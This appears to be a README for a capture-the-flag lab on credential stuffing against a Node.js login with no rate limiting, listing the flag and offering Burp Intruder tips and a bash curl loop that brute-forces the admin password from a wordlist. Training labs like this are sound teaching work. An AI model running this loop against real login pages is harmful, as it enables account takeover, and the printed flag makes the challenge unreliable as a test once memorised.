# Login Cred Stuffing — Easy (No Rate Limit)
**Port:** 10001 | **Stack:** Node.js

## Real-World Context
Akamai recorded 193 billion credential stuffing attempts in 2024. The simplest target: zero rate limiting.

## Objective
Brute-force admin's password using the provided wordlist.
Flag: `FLAG{cred_stuffing_easy_ok}`

## How to Run
`./run.sh` → port 10001

## Tools
- **Burp Intruder** — Sniper on the `password` field, load `../../wordlists/passwords.txt`
- **curl** — loop through the wordlist

## Curl Hints
```bash
while read pw; do
  curl -s -X POST http://localhost:10001/login -d "username=admin&password=$pw" | grep -q FLAG && echo "HIT: $pw" && break
done < ../../wordlists/passwords.txt
```
